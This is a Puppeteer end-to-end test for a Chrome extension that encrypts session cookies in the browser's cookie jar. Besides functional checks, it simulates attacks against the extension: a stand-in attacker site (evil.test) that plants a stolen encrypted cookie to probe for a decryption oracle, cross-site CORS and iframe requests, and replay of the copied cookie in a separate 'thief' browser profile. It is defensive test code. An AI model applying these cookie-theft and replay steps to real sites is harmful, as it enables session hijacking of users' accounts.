// End-to-end test in real Chrome.
//   npm i --no-save puppeteer-core
//   CHROME_PATH=/path/to/chrome npm run build && npm run test:chrome
//
// Starts a local HTTPS site at https://cookielock.test (all hostnames are
// mapped to 127.0.0.1), logs in, and checks that:
//   1. the cookie stored in the browser's jar is encrypted,
//   2. the website still receives the original value,
//   3. the encrypted cookie copied into a different browser is useless.
import https from "node:https";
import { execFileSync } from "node:child_process";
import { mkdtempSync, readFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import assert from "node:assert/strict";
import puppeteer from "puppeteer-core";

const CHROME = process.env.CHROME_PATH || "google-chrome";
const EXT = resolve("dist/chrome");
const PORT = Number(process.env.PORT || 443); // rules match https://host/ (default port)
const SECRET = "SECRET-SESSION-123";

// --- self-signed cert ---
const dir = mkdtempSync(join(tmpdir(), "cl-"));
execFileSync("openssl", [
  "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", "1", "-subj", "/CN=cookielock.test",
  "-keyout", join(dir, "k.pem"), "-out", join(dir, "c.pem"),
], { stdio: "ignore" });

let lastTracked = null;
const server = https.createServer(
  { key: readFileSync(join(dir, "k.pem")), cert: readFileSync(join(dir, "c.pem")) },
  (req, res) => {
    const url = new URL(req.url, `https://${req.headers.host}`);
    if (url.pathname === "/track") {
      lastTracked = req.headers.cookie || "";
      // A public, non-credentialed CORS endpoint: any site may read the
      // response, which is only safe if browsers never attach cookies to it.
      res.setHeader("Access-Control-Allow-Origin", "*");
      res.end(req.headers.cookie || "");
    } else if (url.pathname === "/plant") {
      // Attacker's own site sets a cookie whose value it stole from a jar.
      res.setHeader("Set-Cookie",
        `${url.searchParams.get("n")}=${url.searchParams.get("v")}; Path=/; Secure; HttpOnly; SameSite=Lax`);
      res.end("planted");
    } else if (url.pathname === "/frame") {
      res.setHeader("content-type", "text/html");
      res.end('<iframe src="https://cookielock.test/inner"></iframe>');
    } else if (url.pathname === "/inner") {
      res.setHeader("content-type", "text/html");
      res.end('<script>fetch("/track").then(() => parent.postMessage("done", "*"))</script>');
    } else if (req.url === "/rotate") {
      res.setHeader("Set-Cookie",
        `sid=${SECRET}-v2; Path=/; Domain=cookielock.test; Secure; HttpOnly; SameSite=Lax; Max-Age=3600`);
      res.end("rotated");
    } else if (req.url === "/logout") {
      res.setHeader("Set-Cookie",
        "sid=; Path=/; Domain=cookielock.test; Secure; HttpOnly; Expires=Thu, 01 Jan 1970 00:00:00 GMT");
      res.end("logged out");
    } else if (req.url === "/login") {
      res.setHeader("Set-Cookie", [
        `sid=${SECRET}; Path=/; Domain=cookielock.test; Secure; HttpOnly; SameSite=Lax; Max-Age=3600`,
        "theme=dark; Path=/; Max-Age=3600",
        `sso=${SECRET}-sso; Path=/; Secure; HttpOnly; SameSite=None; Max-Age=3600`,
        `adm=${SECRET}-adm; Path=/admin; Domain=cookielock.test; Secure; HttpOnly; SameSite=Lax; Max-Age=3600`,
        `brief=${SECRET}-brief; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=3`,
      ]);
      res.end("logged in");
    } else {
      res.setHeader("content-type", "text/plain");
      res.end(req.headers.cookie || "");
    }
  }
);
await new Promise((r) => server.listen(PORT, r));

const profile = mkdtempSync(join(tmpdir(), "cl-profile-"));
const launch = (withExt) =>
  puppeteer.launch({
    executablePath: CHROME,
    headless: true,
    pipe: true,
    enableExtensions: withExt ? [EXT] : false,
    userDataDir: withExt ? profile : mkdtempSync(join(tmpdir(), "cl-thief-")),
    args: [
      "--no-sandbox",
      "--ignore-certificate-errors",
      "--no-proxy-server",
      "--host-resolver-rules=MAP * 127.0.0.1",
    ],
  });

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
let failed = false;
const check = (label, fn) => {
  try { fn(); console.log("PASS", label); } catch (e) { failed = true; console.log("FAIL", label, "\n ", e.message); }
};

let browser = await launch(true);
console.log("browser:", await browser.version());
try {
  await sleep(1500); // let the service worker start
  const page = await browser.newPage();
  const echo = async (url) => {
    await page.goto(url);
    return page.evaluate(() => document.body.innerText);
  };

  await page.goto("https://cookielock.test/login");
  await sleep(800); // cookies.onChanged -> encrypt -> rebuild rules

  const cdp = await page.createCDPSession();
  const { cookies } = await cdp.send("Storage.getCookies");
  const sid = cookies.find((c) => c.name === "sid");
  console.log("jar sid =", sid?.value);
  check("cookie in the jar is encrypted", () => assert.match(sid.value, /^cl2\./));
  check("non-HttpOnly cookie left alone", () =>
    assert.equal(cookies.find((c) => c.name === "theme").value, "dark"));

  const seen = await echo("https://cookielock.test/echo");
  console.log("server saw:", seen);
  check("site receives the real value", () => assert.match(seen, new RegExp(`sid=${SECRET}`)));
  check("site still receives other cookies", () => assert.match(seen, /theme=dark/));

  const seenSub = await echo("https://www.cookielock.test/echo");
  check("subdomain receives the real value", () => assert.match(seenSub, new RegExp(`sid=${SECRET}`)));

  const seenJs = await page.evaluate(() => fetch("/echo").then((r) => r.text()));
  check("fetch() from the page receives the real value", () =>
    assert.match(seenJs, new RegExp(`sid=${SECRET}`)));

  // Cookie paths match on "/" boundaries.
  const adm = await echo("https://cookielock.test/admin/x");
  const notAdm = await echo("https://cookielock.test/administrator");
  check("Path=/admin cookie sent to /admin/x", () => assert.match(adm, /adm=SECRET/));
  check("Path=/admin cookie not sent to /administrator", () => assert.doesNotMatch(notAdm, /adm=/));

  // Same-site link navigation (initiator www.cookielock.test -> cookielock.test).
  await page.goto("https://www.cookielock.test/echo");
  await Promise.all([
    page.waitForNavigation(),
    page.evaluate(() => { location.href = "https://cookielock.test/echo"; }),
  ]);
  const seenNav = await page.evaluate(() => document.body.innerText);
  check("same-site navigation receives the real value", () =>
    assert.match(seenNav, new RegExp(`sid=${SECRET}`)));

  // Cross-site link navigation: Lax cookie is sent (top-level GET).
  await page.goto("https://evil.test/echo");
  await Promise.all([
    page.waitForNavigation(),
    page.evaluate(() => { location.href = "https://cookielock.test/echo"; }),
  ]);
  const seenXNav = await page.evaluate(() => document.body.innerText);
  check("cross-site link to the site still logs in (SameSite=Lax)", () =>
    assert.match(seenXNav, new RegExp(`sid=${SECRET}`)));

  // Cross-site request from another site: a SameSite=Lax cookie must NOT be sent.
  await page.goto("https://evil.test/echo");
  lastTracked = null;
  await page.evaluate(() => new Promise((r) => {
    const img = new Image(); img.onload = img.onerror = r; img.src = "https://cookielock.test/track";
  }));
  console.log("cross-site image request sent:", lastTracked);
  check("SameSite=Lax respected for cross-site subrequests", () =>
    assert.doesNotMatch(lastTracked ?? "", /sid=/));

  // --- attacks ---------------------------------------------------------
  // 1. Decryption oracle: an attacker who stole the encrypted jar plants the
  //    stolen value as a cookie on their own site. The extension must not
  //    decrypt it and hand the plaintext to the attacker's server.
  {
    const { cookies: jar } = await cdp.send("Storage.getCookies");
    const stolen = jar.find((c) => c.name === "sid").value;
    await page.goto(`https://evil.test/plant?n=sid&v=${encodeURIComponent(stolen)}`);
    await sleep(800);
    lastTracked = null;
    await page.goto("https://evil.test/track");
    console.log("attacker site received:", lastTracked);
    check("stolen ciphertext planted on another site is not decrypted there", () =>
      assert.doesNotMatch(lastTracked ?? "", new RegExp(SECRET)));
  }

  // 2. Non-credentialed cross-site fetch (default fetch mode, readable via
  //    Access-Control-Allow-Origin: *) must not carry cookies.
  {
    await page.goto("https://evil.test/echo");
    const read = await page.evaluate(() =>
      fetch("https://cookielock.test/track").then((r) => r.text()).catch((e) => String(e)));
    console.log("attacker read via CORS:", read);
    check("cross-site fetch without credentials gets no cookies", () =>
      assert.doesNotMatch(read, new RegExp(SECRET)));
  }

  // 3. Site framed by another site: its own requests are cross-site for
  //    SameSite purposes, so the Lax session cookie must not be sent.
  {
    lastTracked = null;
    await page.goto("https://evil.test/frame");
    await page.evaluate(() => new Promise((r) => {
      addEventListener("message", r); setTimeout(r, 3000);
    }));
    console.log("framed request sent:", lastTracked);
    check("SameSite=Lax respected inside a cross-site iframe", () =>
      assert.doesNotMatch(lastTracked ?? "", new RegExp(`sid=${SECRET}`)));
  }

  // 4. A cookie past its expiry must stop being sent.
  {
    await sleep(3500);
    const later = await echo("https://cookielock.test/echo");
    check("expired cookie is no longer sent", () => assert.doesNotMatch(later, /brief=/));
  }

  // Server rotates the session cookie.
  await page.goto("https://cookielock.test/rotate");
  await sleep(800);
  const rotated = await echo("https://cookielock.test/echo");
  check("rotated cookie reaches the site", () => assert.match(rotated, new RegExp(`sid=${SECRET}-v2(;|$)`)));

  // Attacker: copy the jar's cookie into a different browser profile.
  const thief = await launch(false);
  try {
    const tp = await thief.newPage();
    const tcdp = await tp.createCDPSession();
    await tcdp.send("Network.setCookie", {
      name: "sid", value: sid.value, domain: ".cookielock.test", path: "/", secure: true, httpOnly: true,
    });
    await tp.goto("https://cookielock.test/echo");
    const thiefSeen = await tp.evaluate(() => document.body.innerText);
    console.log("server saw from thief:", thiefSeen);
    check("stolen cookie is useless elsewhere", () => assert.doesNotMatch(thiefSeen, new RegExp(SECRET)));
  } finally {
    await thief.close();
  }
  // Restart the browser: key must persist and rules must be rebuilt.
  await browser.close();
  browser = await launch(true);
  await sleep(1500);
  const p2 = await browser.newPage();
  await p2.goto("https://cookielock.test/echo");
  const afterRestart = await p2.evaluate(() => document.body.innerText);
  console.log("after restart server saw:", afterRestart);
  check("still logged in after browser restart", () =>
    assert.match(afterRestart, new RegExp(`sid=${SECRET}-v2(;|$)`)));

  // Logout deletes the cookie.
  await p2.goto("https://cookielock.test/logout");
  await p2.goto("https://cookielock.test/echo");
  const afterLogout = await p2.evaluate(() => document.body.innerText);
  console.log("after logout server saw:", afterLogout);
  check("logout clears the cookie", () => assert.doesNotMatch(afterLogout, /sid=/));
} finally {
  await browser.close();
  server.close();
}
process.exit(failed ? 1 : 0);
